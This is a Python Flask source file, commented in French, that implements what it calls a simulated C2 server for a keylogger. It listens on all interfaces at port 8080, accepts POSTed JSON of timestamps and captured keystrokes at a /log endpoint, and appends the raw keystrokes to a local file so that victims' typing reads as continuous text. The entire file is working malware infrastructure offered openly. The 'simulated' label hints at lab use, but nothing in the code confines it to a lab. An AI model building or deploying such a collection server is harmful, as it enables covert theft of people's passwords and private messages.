from flask import Flask, request, jsonify
import threading
import time
import os

app = Flask(__name__)

# --- Configuration ---
LOG_FILE_PATH = "keylogger_received_logs.txt"

def initialize_log_file():
    """Crée le fichier de log s'il n'existe pas, sans écrire d'en-tête, 
    pour garder le fichier brut."""
    if not os.path.exists(LOG_FILE_PATH):
        try:
            # Créer un fichier vide
            with open(LOG_FILE_PATH, "w", encoding="utf-8") as f:
                pass
            print(f"[INFO] Fichier de logs brut créé: {LOG_FILE_PATH}")
        except Exception as e:
            print(f"[ERREUR] Impossible de créer le fichier de logs: {e}")

def write_to_log_file(keystrokes):
    """
    Écrit UNIQUEMENT le contenu des frappes reçues (keystrokes) de manière 
    continue pour former des phrases.
    """
    try:
        # Utilisation du mode 'a' (append)
        with open(LOG_FILE_PATH, "a", encoding="utf-8") as f:
            # Écrit uniquement les frappes sans séparateur ni retour à la ligne
            f.write(keystrokes)
    except Exception as e:
        print(f"[ERREUR] Impossible d'écrire dans le fichier de logs: {e}")

@app.route('/log', methods=['POST'])
def receive_log():
    """Endpoint pour recevoir et stocker les logs du keylogger."""
    try:
        data = request.get_json()
        timestamp = data.get('timestamp', 'N/A')
        keystrokes = data.get('keystrokes', 'N/A')
        
        # 1. Stockage brut et continu dans le fichier
        write_to_log_file(keystrokes)

        # 2. Affichage console (pour le debug/monitoring)
        print("-" * 30)
        print(f"[{timestamp}] Log reçu. T: {len(keystrokes)} chars. Écrit en mode continu.")
        print("-" * 30)
        
        # 3. Répondre 200 OK
        return jsonify({"status": "success", "message": "Logs received and stored"}), 200
    except Exception as e:
        print(f"Erreur lors de la réception des logs: {e}")
        return jsonify({"status": "error", "message": str(e)}), 400

def run_server():
    """Lance le serveur Flask sur le port 8080."""
    # Initialiser le fichier de log avant de démarrer l'écoute
    initialize_log_file() 
    
    print("="*50)
    print("SERVEUR C2 SIMULÉ - DÉMARRAGE (STOCKAGE BRUT)")
    print(f"Écoute sur http://<VOTRE_IP_LOCALE>:8080/log") 
    print(f"Logs enregistrés de manière **brute et continue** dans: {LOG_FILE_PATH}")
    print("Appuyez sur Ctrl+C pour arrêter le serveur.")
    print("="*50)
    
    # Utilisation de host='0.0.0.0' pour l'accessibilité réseau
    app.run(host='0.0.0.0', port=8080, debug=False)


if __name__ == '__main__':
    run_server()